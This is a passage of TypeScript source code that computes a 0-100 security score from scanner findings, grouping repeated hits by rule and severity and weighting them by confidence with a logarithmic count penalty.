 * forty identical low-severity hits do not outweigh one critical bug.
 */
export function securityScore(findings: Finding[]): number {
  const groups = new Map<string, { sev: Severity; n: number; conf: number }>()
  for (const f of findings) {
    const k = `${f.rule}|${f.severity}`
    const g = groups.get(k) ?? { sev: f.severity, n: 0, conf: 0 }
    g.n++; g.conf = Math.max(g.conf, CONF[f.confidence])
    groups.set(k, g)
  }
  let penalty = 0
  for (const g of groups.values()) penalty += SEVERITY_META[g.sev].weight * g.conf * (1 + Math.log2(g.n))
  return Math.max(0, Math.round(100 - penalty))
}
